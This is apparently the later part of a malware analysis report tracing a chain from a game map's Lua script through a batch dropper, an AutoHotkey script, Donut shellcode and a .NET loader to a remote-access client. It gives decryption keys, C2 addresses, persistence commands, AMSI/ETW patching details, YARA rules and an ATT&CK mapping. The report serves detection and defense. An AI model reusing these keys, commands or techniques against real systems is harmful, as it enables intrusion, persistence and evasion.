| 0x5212B | FUN_0005212b | Overwrites the start of `ntdll!EtwEventWrite` with a return | 0x52EA0 |
| 0x52C91 | FUN_00052c91 | `CLRCreateInstance` → `GetRuntime("v4.0.30319")` → `IsLoadable` → `GetInterface(CorRuntimeHost)` (fallback `CorBindToRuntime`) → `Start` → `CreateDomain("MWMPCR6C")` → `SAFEARRAY` of `VT_UI1` → `AppDomain.Load_3`; zeroes both module copies | 0x52EA0 |
| 0x53270 | FUN_00053270 | `get_EntryPoint`, `GetParameters`, `Invoke_3` with an empty string array if needed | 0x52EA0 |
| 0x5275D | FUN_0005275d | Release, `UnloadDomain`, `Stop` | 0x52EA0 |
| 0x54447 / 0x5254C / 0x526F1 | — | PEB loader-list walk; export lookup by Maru hash; forwarded exports | API resolution |
| 0x5424E / 0x542EC | — | Module by name or `LoadLibraryA`; export by name or ordinal | 0x52EA0, 0x52030, 0x5212B |
| 0x5448A / 0x54551 | — | Maru hash; Speck 64/128, 27 rounds | 0x5254C, 0x52EA0 |
| 0x545B4 | — | Chaskey (16 rounds) in counter mode | 0x52EA0 |
| 0x548BC / 0x548E0 / 0x548F5 / 0x5491C | — | memcpy, memset, strcmp, case-insensitive compare | many |

Instance fields (decrypted): master key `55ea7491443abd8f3fe70413b83efa26`, counter `6f93f7ae4dcaeae0bee9dac55d35307f`, IV `0xdf697778b2ac3389`, signature `CFP6X6P9`, MAC `0xd1f46debdcdb23f2` (equals Maru(signature, IV)), instance type 1 (embedded), module type 2 (.NET EXE), compression 1 (none), runtime `v4.0.30319`, domain `MWMPCR6C`, class/method/arguments empty, module length 0x50400. All 63 API hashes resolve against export lists of kernel32 (25), shell32 (1), oleaut32 (9), wininet (10), mscoree (2), ole32 (3) and ntdll (13). Not reached in this configuration: the HTTP download (0x52194), the unmanaged PE loader (0x535D0), the VBScript/JScript host (0x53E3E) and aPLib (0x546BF).

### Stage 5: .NET loader `Loader`

`payload_module.exe`, 328,704 bytes, `b947784a802dffb0b691bd1736896ba25f7aae37c1f2073b69d9ce5e664e25d9`; PE32 .NET x86, .NET Framework 4.0, types `<Module>` and `PCLoader`.

| Token / RVA | Method | Actions | Callers / callees |
|---|---|---|---|
| 0x06000005 / 0x20F8 | `PCLoader::Main` | `SetProcessDPIAware`; `AssemblyResolve += R`; read resource `PayloadSource.zip` (35,552 bytes); `TripleDES` CBC PKCS7, key `53f2d4cac683b0b928147e10ef8c62bf869f3b071c9a4d1c`, IV `99f0488e3beae6de`; skip 4 bytes (length 76,288); GZip; `Assembly.Load`; invoke the first public static `void` method without parameters | Donut 0x53270 → `R` (indirect), `GClass0::smethod_0` of `inner` |
| 0x06000003 / 0x2068 | `PCLoader::R` | For names containing `protobuf`, load the resource `protobuf-net.dll` once and return it | CLR resolver |
| 0x06000004 | `SetProcessDPIAware` | P/Invoke `user32.dll` | `Main` |

### Stage 6: .NET client `inner`

`payload_inner.dll`, 76,288 bytes, `a459baddff76c32d77d5f566468b368d70663b253d9b4ad1a7cb14f3ae924bbb`; .NET Framework 4.0 x86 DLL; names deobfuscated by de4dot. `Class10` records Nerdbank.GitVersioning 3.5.119.9565 with the date 2025-02-10 14:48:09 UTC.

Configuration (`Class9::smethod_3`, 0x0600007F/0x6C9C; Base64 → GZip → protobuf `GClass3`): host `104.254.90.162`, port `28471`, Base64 PKCS#12 certificate (2,366 bytes, `1d3317a17a6a84a465c3751fa53e173be326e5e095079fa5ef96d28cc41cb273`; `CN=PureRAT Agent`, serial `ECCFA75B03976BC7`, valid 2026-05-22 to 2036-05-20, RSA 2048), group `Default`, install false, prevent-sleep false, install file name absent, install folder variable `APPDATA`, mutex name absent.

| Token / RVA | Method | Actions |
|---|---|---|
| 0x0600008B / 0x77D3 | `GClass0::smethod_0` | Entry; `UnhandledException += smethod_1`; `Class9::smethod_4` |
| 0x0600008C / 0x7800 | `GClass0::smethod_1` | On a terminating exception: sleep 2 s, restart the process image hidden unless it is under the Windows folder, `Environment.Exit(0)` |
| 0x06000080 / 0x6CD0 | `Class9::smethod_4` | Main loop: DPI awareness; configuration and certificate; mutex (15 s wait); optional install and sleep-prevention threads (off); connect, `SslStream` with `smethod_8`, `AuthenticateAsClient(host, null, SslProtocols.Tls, false)`, 300 s time-outs; keep-alive timer 20–60 s; send the host report; read 4-byte length + body and dispatch each message on a new thread; on failure sleep 5 s and reconnect |
| 0x06000081 / 0x718C | `Class9::smethod_5` | Hosts and ports from the registry copy of the configuration if present, else embedded; each host in order, resolving DNS names (`Class9::d`, 0x748C); 512,000-byte socket buffers |
| 0x06000083 / 0x74CC, 0x06000084 / 0x7574 | `Class9::smethod_6`, `smethod_7` | Empty ping `GClass8`; 1 ms counter for the reply |
| 0x06000085 / 0x75A8 | `Class9::smethod_8` | TLS validation: `configuredCert.Equals(serverCert)` |
| 0x06000086 / 0x75B8 | `Class9::h` | Lock; protobuf + GZip; 4-byte length; chunks of up to 512,000 bytes |
| 0x06000087 / 0x7698, 0x06000088 / 0x76B4 | `Class9::i`, `smethod_9` | Send error string (`GClass9`); disconnect |
| 0x06000051 / 0x4EBC | `Class2::method_0` | Dispatcher: `GClass8` ping reply (counter, idle time, window title, screenshot); `GClass3` new configuration stored in the registry, then reconnect; `GClass11` plugin stored or read from the registry and run by `Class5`; `GClass10` plugin start/stop by `Class1` |
| 0x06000069 / 0x66E0 | `Class5::method_1` | `Assembly.Load` (reusing an already-loaded assembly of the same name when the host is PowerShell or has `System.Management.Automation` loaded) or `Thread.GetDomain().Load`; invoke `GetExportedTypes()[0].GetMethods()[0]` with the serialised host report and a server string |
| 0x0600000E / 0x2094, 0x06000012 / 0x21FC | `Class1::smethod_0`, `smethod_3` | Persistent plugin: create an instance of the first exported type; methods 0 and 1 started or stopped by `GClass10.Boolean_0` |
| 0x06000073 / 0x68F4, 0x06000074 / 0x6974 | `Class7::smethod_0`, `smethod_1` | Read/write binary values under `HKCU\Software\<host ID>` |
| 0x0600006F / 0x6828 | `Class6::smethod_0` | `new Mutex(false, name)`, `WaitOne(15000)` |
| 0x06000077 / 0x69F0, 0x06000078 / 0x6AC8 | `Class8::pwfVayjWiK`, `smethod_0` | Install (off): copy to `%APPDATA%\<name>` and register a task through `powershell.exe -NoProfile -ExecutionPolicy Bypass -Enc` with `Register-ScheduledTask … -RepetitionInterval (New-TimeSpan -Minutes 5) … -Force` (`-RunLevel Highest` for administrators) |
| 0x0600005C / 0x5CE8 | `Class4::smethod_0` | Host ID: MD5 of `Win32_Processor.ProcessorId`, `Win32_DiskDrive.SerialNumber`, `Win32_PhysicalMemory.SerialNumber`, user domain and `user[domain]`, uppercase hex |
| 0x0600005E / 0x5E64 | `Class4::smethod_2` | `root\SecurityCenter2` `AntiVirusProduct` display names |
| 0x06000060 / 0x5FE4, 0x06000062 / 0x61E0 | `Class4::smethod_3`, `smethod_5` | Role (`Administrator`/`User`); OS caption + ` 32Bit`/` 64Bit` |
| 0x06000063 / 0x63E8 | `Class4::smethod_6` | Camera: `Win32_PnPEntity` with `PNPClass` `Image` or `Camera` |
| 0x06000065 / 0x64D8 | `Class4::i` | Screenshot: `CopyFromScreen`, 640×480 bicubic, JPEG quality 60 |
| 0x06000055 / 0x5094 | `Class3::smethod_0` | Presence list: 48 wallet/authenticator extension IDs × 35 Chromium-family profiles under `%LOCALAPPDATA%`; Atomic, Bitcoin-Qt, Dash-Qt, Litecoin-Qt, Electrum, Ethereum, Exodus, Jaxx, Zcash, Foxmail (comparison cannot match), Telegram, Ledger Live |
| 0x06000057 / 0x5BAC, 0x06000058 / 0x5C54 | `Class3::smethod_2`, `d` | Idle time (`GetLastInputInfo`); foreground window title |
| 0x06000059 / 0x5CA4 | `Class3::smethod_3` | `SetThreadExecutionState(0x80000003)` (off) |
| 0x06000090 / 0x78A0, 0x06000091 / 0x78EC | `GClass1::smethod_0`, `smethod_1` | protobuf + GZip encode/decode |

Messages derive from `GClass2` with `ProtoInclude` tags 1 `GClass4` (host report), 2 `GClass8` (ping), 3 `GClass9` (error), 4 `GClass7` (plugin context), 5 `GClass11` (plugin), 35 `GClass6`, 38 `GClass3` (configuration), 86 `GClass10` (persistent plugin).

Not analysed or unreachable: `Class12` (60 methods, 0x0600001B–0x0600004D), a remnant of a protector runtime that references an absent resource; it is unreachable because `Class16::kLjw4iIsCLsZtxc4lksN0j` (0x0600004E/0x4EAF), called by every static constructor, is a bare `ret`, and there is no module constructor. `Class11` (delegate resolver) has no callers. Plugins are not in the evidence. `protobuf-net` 2.4.0.0 is a third-party library and was not reverse engineered.

### Decoding and YARA-relevant features

- Stage 3 → 4: the script's data decrypts to the shellcode; the method is part of the script and is left for manual analysis.
- Stage 4: Chaskey-CTR with the key and counter in the instance header; MAC = Maru(`CFP6X6P9`, IV). The stub at 0x51BC5 starts with `59 5A 51 52 81 EC D4 02 00 00 53 55 56`.
- Stage 5: 3DES-CBC (Base64 key and IV as UTF-16 user strings), 4-byte length, GZip.
- Stage 6: configuration Base64 → GZip → protobuf; certificate Base64 PKCS#12 with an empty password.

## Detection

- **File.** `SecurityHealthSystray.exe` with AutoHotkey version information, or any AutoHotkey interpreter, under `%APPDATA%\Microsoft\Windows\Security\Health\` (the genuine `SecurityHealthSystray.exe` is in `C:\Windows\System32`); `HealthTelemetry.ahk` in the same folder; `AutoHotkeyU64.exe`/`.ahk` in `%LOCALAPPDATA%\Microsoft\Windows\Explorer\NotifyIcon\History\Cache\Settings`; `%TEMP%\fragsurf_payload.log` and `%TEMP%\fs.bat`; Fragsurf maps with a `brush_scriptable` entity whose script uses `luanet` with `WebClient` or `Process`.
- **Registry.** Task `\HealthTelemetrySync` under `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache`; `HKCU\Software\<32 uppercase hex>` keys with binary values named by the same hex string.
- **Process.** `schtasks /Create /F /TN "HealthTelemetrySync" /XML` from an AutoHotkey process; `amsi.dll`, `mscoree.dll` and `clr.dll` loading into an AutoHotkey process; `powershell -WindowStyle Hidden … Start-Process cmd … go` from a batch file; `curl -sL -o` into the NotifyIcon cache folder; an AutoHotkey process making outbound TCP connections; `%TEMP%\Tmp*.tmp` files of 2,366 bytes created and deleted by an AutoHotkey process.
- **Network.** TCP 28471 to `104.254.90.162`; TLS 1.0 ClientHello to that address (no SNI expected, because the client authenticates against an IP literal); a server certificate with subject and issuer `CN=PureRAT Agent`; HTTPS to `goawaythisisntforyou.com`.

```yara
rule Fragsurf_Map_Lua_Downloader
{
    meta:
        description = "Fragsurf map.json with a brush_scriptable entity whose Lua script uses luanet to download and start a batch file"
        sha256 = "2c4a635facdb1f4109fddbbc27a9aeddd2b7eb44080955274524b6933bcc62a9"
    strings:
        $e  = "\"ClassName\":\"brush_scriptable\"" ascii
        $l1 = "luanet.import_type('System.Net.WebClient')" ascii
        $l2 = "luanet.import_type('System.Diagnostics.ProcessStartInfo')" ascii
        $l3 = "DownloadFile" ascii
        $l4 = "fragsurf_payload.log" ascii
    condition:
        filesize < 5MB and $e and $l1 and $l2 and 1 of ($l3, $l4)
}

rule Fragsurf_Batch_AHK_Dropper
{
    meta:
        description = "fs.bat: hidden relaunch, AutoHotkey interpreter and script download to a NotifyIcon cache folder"
        sha256 = "c8fc165d2fbc8c75c456ccbd053e37d59d52c4fe4dc5e7d3d360f80e9d511966"
    strings:
        $d  = "\\Microsoft\\Windows\\Explorer\\NotifyIcon\\History\\Cache\\Settings" ascii nocase
        $c1 = "curl -sL -o" ascii
        $c2 = "AutoHotkeyU64.ahk" ascii
        $c3 = "Start-Process cmd -ArgumentList" ascii
        $c4 = "GTR 800000" ascii
    condition:
        filesize < 20KB and $d and 3 of ($c*)
}

rule AHK_Script_HealthTelemetry_Persistence
{
    meta:
        description = "AutoHotkey script that names the HealthTelemetrySync task and the Security\\Health copy folder"
        sha256 = "a1d68abac0c47bcb91ec1caa2dbdabde2203ab04d037639f38a199beb52a07d4"
    strings:
        $t = "HealthTelemetrySync" ascii
        $d = "\\Microsoft\\Windows\\Security\\Health" ascii
        $e = "SecurityHealthSystray.exe" ascii
        $s = "HealthTelemetry.ahk" ascii
        $h = "#NoTrayIcon" ascii
    condition:
        filesize > 300KB and filesize < 2MB and $h and $t and 2 of ($d, $e, $s)
}

rule Donut_x86_Loader_Stub
{
    meta:
        description = "Donut x86 shellcode: leading call over the instance, stub prologue, repeated fs:[0x18] TEB reads"
        sha256 = "343ed0db6298b63dc40da1395da960d39954c055cd0e3ff18bf5f98a3e651e56"
    strings:
        $boot = { 59 5A 51 52 81 EC D4 02 00 00 53 55 56 }
        $teb  = { 64 A1 18 00 00 00 }
    condition:
        uint8(0) == 0xE8 and $boot and #teb >= 3
}

rule DotNet_PCLoader_3DES_Resource
{
    meta:
        description = ".NET loader 'Loader' (PCLoader): 3DES-CBC resource PayloadSource.zip, GZip, Assembly.Load"
        sha256 = "b947784a802dffb0b691bd1736896ba25f7aae37c1f2073b69d9ce5e664e25d9"
    strings:
        $c  = "PCLoader" ascii
        $r1 = "PayloadSource.zip" wide
        $r2 = "protobuf-net.dll" wide
        $k  = "U/LUysaDsLkoFH4Q74xiv4afOwccmk0c" wide
        $iv = "mfBIjjvq5t4=" wide
    condition:
        uint16(0) == 0x5A4D and ($k or $iv or ($c and $r1 and $r2))
}

rule DotNet_ProtobufTLS_Client_inner
{
    meta:
        description = ".NET client 'inner': protobuf-net over pinned TLS, WMI host ID, wallet presence list, registry plugin store"
        sha256 = "a459baddff76c32d77d5f566468b368d70663b253d9b4ad1a7cb14f3ae924bbb"
    strings:
        $s1 = "Register-ScheduledTask -TaskName '" wide
        $s2 = "SELECT * FROM Win32_PnPEntity WHERE (PNPClass = 'Image' OR PNPClass = 'Camera')" wide
        $s3 = "root\\SecurityCenter2" wide
        $s4 = "System.Management.Automation" wide
        $s5 = "ibnejdfjmmkpcnlpebklmnkoeoihofec" wide
        $s6 = "Fenrir Inc\\Sleipnir5\\setting\\modules\\ChromiumViewer\\" wide
        $s7 = "4.4.1" wide
        $m  = "kLjw4iIsCLsZtxc4lksN0j" ascii
    condition:
        uint16(0) == 0x5A4D and (5 of ($s*) or ($m and 3 of ($s*)))
}
```

The rules were run with YARA 4.5.0. Each matches its target file: both script copies and the `to_triage.zip` copy for the script rule. None matched the files under `/opt`, `/usr/bin`, `/usr/share` or `/usr/lib/mono` on the analysis host. They were not run against a wider corpus. The Donut rule matches decrypted shellcode (on disk or in a memory dump), not the script that carries it.

## MITRE ATT&CK

| Tactic | Technique | Evidence |
|---|---|---|
| Execution | T1059.011 Lua † | Map entity script through `luanet` (code only) |
| Execution | T1059.003 Windows Command Shell | `fs.bat` (code only); `cmd.exe /c schtasks …` (observed) |
| Execution | T1059.001 PowerShell † | Hidden relaunch in `fs.bat` (code only) |
| Execution | T1059.010 AutoHotKey & AutoIT † | AutoHotkey interpreter running the script (observed) |
| Execution | T1053.005 Scheduled Task | `HealthTelemetrySync` (observed) |
| Persistence | T1053.005 Scheduled Task | Logon trigger, task action in Regshot (observed) |
| Defense Evasion | T1036.005 Match Legitimate Name or Location † | `SecurityHealthSystray.exe` in `Microsoft\Windows\Security\Health`; task description `Windows Security health monitoring` (observed) |
| Defense Evasion | T1564.001 Hidden Files and Directories † | `attrib +h` on the download folder (code only) |
| Defense Evasion | T1564.003 Hidden Window † | `-WindowStyle Hidden` relaunch (code only) |
| Defense Evasion | T1070.004 File Deletion † | `fs.bat` deletes itself (code only); task XML deleted (observed) |
| Defense Evasion | T1027 Obfuscated Files or Information † | Encrypted script data, Donut instance, 3DES resource, compressed configuration (static reproduction) |
| Defense Evasion | T1140 Deobfuscate/Decode Files or Information † | Runtime decryption in stages 3–6 (static reproduction; CLR load observed) |
| Defense Evasion | T1562.001 Disable or Modify Tools † | AMSI and ETW routines in the Donut stub (code only) |
| Defense Evasion | T1620 Reflective Code Loading † | `AppDomain.Load_3` from a byte array; `Assembly.Load` of the client and plugins (code; CLR load observed) |
| Defense Evasion | T1112 Modify Registry † | Configuration and plugins under `HKCU\Software\<host ID>` (code; key creation observed) |
| Discovery | T1082 System Information Discovery † | WMI processor, disk, memory, OS (code; WMI DLL loads observed) |
| Discovery | T1518.001 Security Software Discovery † | `root\SecurityCenter2` `AntiVirusProduct` (code only) |
| Discovery | T1033 System Owner/User Discovery † | `user[domain]`, role (code only) |
| Discovery | T1120 Peripheral Device Discovery † | Camera query (code only) |
| Discovery | T1010 Application Window Discovery † | Foreground window title (code only) |
| Discovery | T1083 File and Directory Discovery † | Wallet extension and application folders (code only) |
| Discovery | T1012 Query Registry † | `strDataDir` of wallet applications (code only) |
| Collection | T1113 Screen Capture † | 640×480 JPEG screenshot (code only) |
| Command and Control | T1105 Ingress Tool Transfer † | `WebClient.DownloadFile`, `curl` (code only); server-sent plugins (code only) |
| Command and Control | T1095 Non-Application Layer Protocol † | Length-prefixed GZip protobuf over TCP (code only) |
| Command and Control | T1573.002 Asymmetric Cryptography † | TLS 1.0 with a pinned certificate (code; TCP observed) |
| Command and Control | T1571 Non-Standard Port † | TCP 28471 (observed) |

† Mapping made by this analysis; not in the Triage matrix. The Triage matrix lists T1059, T1059.003, T1053, T1053.005 and T1614.001.

Techniques deliberately not tagged:

- **T1614.001 System Language Discovery.** In the Triage matrix, but attributed to several processes, including system processes; no analysed stage queries the language.
- **T1055 Process Injection.** The `WriteProcessMemory` signature lists parent-to-child process creation; the shellcode runs in the AutoHotkey process itself.
- **T1486 Data Encrypted for Impact.** The ransomware tag comes from Notepad opening the script.
- **T1056.001 Keylogging.** `SetWindowsHookEx` is attributed to `OpenWith.exe`.
- **T1005, T1555 and T1539.** The wallet code checks folder and value presence only, and no file content or credential is read.
- **T1547.** No Run key or startup folder entry is written; the Regshot `StartupApproved` changes are not linked to the sample.
- **T1204.002 User Execution.** How the map reaches a user and when the game runs the script is not established.

## Confidence and limits

**Observed.** From Procmon, Regshot and Triage: the `HealthTelemetrySync` task, its action and its creation commands; the copies in `Security\Health`; the deletion of the task XML; the image loads of `amsi.dll`, the CLR, WMI and `schannel` into the AutoHotkey process; the certificate temp files (the Triage copy's hash equals the decoded configuration's certificate); the `HKU\…\SOFTWARE\BFBF17313E78D6A516263FFF0278ECB8` key; TCP attempts to `104.254.90.162:28471` (13 unanswered in Triage, 29 connections in the local run, each closed by the remote side).

**From the code only.** The map script and `fs.bat` (download URLs, hidden relaunch, hidden folder, self-deletion), because neither environment started from these stages. Also from the code only: the Donut AMSI and ETW changes, the TLS handshake and pinning, the host report contents, the command dispatcher, the plugin handling, the registry store and the disabled install routine. The decryption of every stage was reproduced statically. The Donut MAC and all 63 API hashes verify.

**Inferred.** That the 95-byte local send is a TLS ClientHello; that the 26 s retry interval in Triage combines the 5 s sleep with SYN retransmissions; that `GEnum0` and the unnamed message classes (`GClass6`) relate to plugin functions.

**Not established.** How the map reaches users and when the game runs its script. Whether `goawaythisisntforyou.com` served these exact files. What started `SecurityHealthSystray.exe` without arguments in Triage. The origin of the third script hash `d4456bf26dfadb1cb457ad3b4248bb97f55a66444f2e7e8b10d9a6880c506bcf` listed by Triage. Whether the local run reached the real server or a lab simulation. The server's commands and any plugins. The AutoHotkey script's internal logic, which is left for manual analysis. The interpreter was identified by its version resource and was not compared with an official release build.

Evidence not analysed: the PNG and HDR textures in the map folder, beyond their file types; the Triage memory dumps of PID 3324; the `protobuf-net` library.

## References

- Donut shellcode generator, TheWover and odzhan, source repository (instance format, Chaskey, Maru).
- AutoHotkey v1.1 documentation: script file selection when the interpreter starts without arguments.
- Microsoft Learn: `ICLRMetaHost`, `ICorRuntimeHost`, `AppDomain.Load`, `SslStream.AuthenticateAsClient`, Task Scheduler XML schema.
- protobuf-net 2.4.0 (Marc Gravell).
- MITRE ATT&CK Enterprise matrix, techniques listed in the table above.
